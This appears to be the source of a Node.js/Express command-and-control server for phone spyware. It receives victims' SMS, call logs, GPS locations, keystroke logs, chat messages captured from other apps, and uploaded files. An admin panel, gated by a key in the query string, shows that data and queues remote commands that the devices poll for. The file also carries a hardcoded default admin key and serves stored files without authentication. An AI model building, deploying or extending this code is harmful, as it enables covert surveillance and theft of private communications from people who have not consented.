const express = require('express');
const { Pool } = require('pg');
const multer = require('multer');
const crypto = require('crypto');
const P = require('./panel');

const app = express();
const pool = new Pool({
  connectionString: process.env.DATABASE_URL,
  ssl: { rejectUnauthorized: false }
});
const ADMIN = process.env.ADMIN_KEY || 'ganti-kunci-ini';
const upload = multer({
  storage: multer.memoryStorage(),
  limits: { fileSize: 15 * 1024 * 1024 }
});

app.use(express.json({ limit: '2mb' }));
const q = (t, p) => pool.query(t, p);

async function devAuth(req, res, next) {
  try {
    const dev = req.header('X-Device-Id') || '';
    const tok = (req.header('Authorization') || '').replace('Bearer ', '');
    const r = await q('SELECT id FROM devices WHERE device_id=$1 AND token=$2', [dev, tok]);
    if (!r.rowCount) return res.status(401).json({ ok: false });
    req.dev = r.rows[0].id;
    await q('UPDATE devices SET last_seen=now() WHERE id=$1', [req.dev]);
    next();
  } catch (e) { res.status(500).json({ ok: false }); }
}

app.post('/v1/register', async (req, res) => {
  const { email, device_id, model, brand } = req.body;
  if (!device_id) return res.status(400).json({ ok: false });
  const token = crypto.randomBytes(24).toString('hex');
  await q(`INSERT INTO devices (device_id, token, email, model, brand)
           VALUES ($1,$2,$3,$4,$5)
           ON CONFLICT (device_id) DO UPDATE
           SET token=EXCLUDED.token, email=EXCLUDED.email, model=EXCLUDED.model`,
          [device_id, token, email, model, brand]);
  res.json({ ok: true, token });
});

app.post('/v1/ingest/sms', devAuth, async (req, res) => {
  const { address, body, dir, ts } = req.body;
  await q('INSERT INTO sms (device,address,body,dir,ts) VALUES ($1,$2,$3,$4,$5)',
    [req.dev, address, body, dir, ts]);
  res.json({ ok: true });
});

app.post('/v1/ingest/call', devAuth, async (req, res) => {
  const { number, type, duration, ts } = req.body;
  await q('INSERT INTO calls (device,number,type,duration,ts) VALUES ($1,$2,$3,$4,$5)',
    [req.dev, number, type, duration, ts]);
  res.json({ ok: true });
});

app.post('/v1/ingest/location', devAuth, async (req, res) => {
  const { lat, lng, acc, ts } = req.body;
  await q('INSERT INTO locations (device,lat,lng,acc,ts) VALUES ($1,$2,$3,$4,$5)',
    [req.dev, lat, lng, acc, ts]);
  res.json({ ok: true });
});

app.post('/v1/ingest/keylog', devAuth, async (req, res) => {
  const { app: a, pkg, text, ts } = req.body;
  await q('INSERT INTO keylogs (device,app,pkg,text,ts) VALUES ($1,$2,$3,$4,$5)',
    [req.dev, a, pkg, text, ts]);
  res.json({ ok: true });
});

app.post('/v1/ingest/chat', devAuth, async (req, res) => {
  const { app: a, from, text, ts } = req.body;
  await q('INSERT INTO chats (device,app,sender,text,ts) VALUES ($1,$2,$3,$4,$5)',
    [req.dev, a, from, text, ts]);
  res.json({ ok: true });
});

app.post('/v1/ingest/heartbeat', devAuth, async (req, res) => {
  const { battery, charging } = req.body;
  await q('UPDATE devices SET battery=$2, charging=$3, last_seen=now() WHERE id=$1',
    [req.dev, battery, charging]);
  res.json({ ok: true });
});

app.post('/v1/ingest/file', devAuth, upload.single('file'), async (req, res) => {
  if (!req.file) return res.status(400).json({ ok: false });
  await q('INSERT INTO files (device,kind,name,mime,data) VALUES ($1,$2,$3,$4,$5)',
    [req.dev, req.body.kind || 'file', req.file.originalname, req.file.mimetype, req.file.buffer]);
  res.json({ ok: true });
});

app.post('/v1/ingest/camera_status', devAuth, (req, res) => res.json({ ok: true }));
app.post('/v1/commands/ack', devAuth, (req, res) => res.json({ ok: true }));

app.get('/v1/commands', devAuth, async (req, res) => {
  const r = await q('SELECT id, code FROM commands WHERE device=$1 AND sent_at IS NULL ORDER BY id LIMIT 10', [req.dev]);
  for (const row of r.rows) await q('UPDATE commands SET sent_at=now() WHERE id=$1', [row.id]);
  res.json({ commands: r.rows.map(x => ({ code: x.code })) });
});

app.get('/files/:id', async (req, res) => {
  const r = await q('SELECT mime, data FROM files WHERE id=$1', [req.params.id]);
  if (!r.rowCount) return res.status(404).end();
  res.set('Content-Type', r.rows[0].mime || 'application/octet-stream');
  res.set('Cache-Control', 'public, max-age=86400');
  res.send(r.rows[0].data);
});

app.get('/', (req, res) => res.redirect('/panel?key=' + (req.query.key || '')));

app.get('/panel', async (req, res) => {
  const key = req.query.key || '';
  if (key !== ADMIN) return res.status(401).type('html').send(P.denied());

  const devs = (await q('SELECT * FROM devices ORDER BY last_seen DESC LIMIT 30')).rows;
  if (!devs.length) return res.type('html').send(P.emptyPage());

  const dev = devs.find(d => String(d.id) === String(req.query.d)) || devs[0];
  const view = req.query.v || 'dash';
  const body = await P.viewBody(view, dev, key, q);
  res.type('html').send(P.shell(key, dev, devs, view, body));
});

app.get('/panel/cmd', async (req, res) => {
  if (req.query.key !== ADMIN) return res.status(401).end();
  await q('INSERT INTO commands (device,code) VALUES ($1,$2)', [req.query.device, req.query.code]);
  res.redirect('/panel?key=' + ADMIN + '&d=' + req.query.device + '&v=' + (req.query.v || 'cmd'));
});

require('./panel2').routes(app, { q, upload, devAuth, ADMIN });
const port = process.env.PORT || 3000;
app.listen(port, () => console.log('jalan di ' + port));
